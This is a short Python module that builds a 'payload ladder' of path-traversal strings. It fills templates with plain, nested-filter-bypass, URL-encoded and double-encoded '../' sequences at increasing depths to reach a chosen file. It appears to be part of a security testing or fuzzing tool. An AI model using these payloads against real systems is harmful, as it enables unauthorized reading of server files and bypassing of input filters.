"""Builds the payload ladder from config templates."""


def build(technique, template, file, depth):
    return template.format(
        up="../" * depth, up_nested="....//" * depth, up_enc="%2e%2e%2f" * depth,
        up_dbl="%252e%252e%252f" * depth, file=file)


def ladder(cfg, file):
    """Yield (technique, depth, raw_value): simplest technique first, shallow depth first."""
    for tech, tpl in cfg["techniques"].items():
        depths = [0] if "{up" not in tpl else range(1, cfg["max_depth"] + 1)
        for d in depths:
            yield tech, d, build(tech, tpl, file, d)
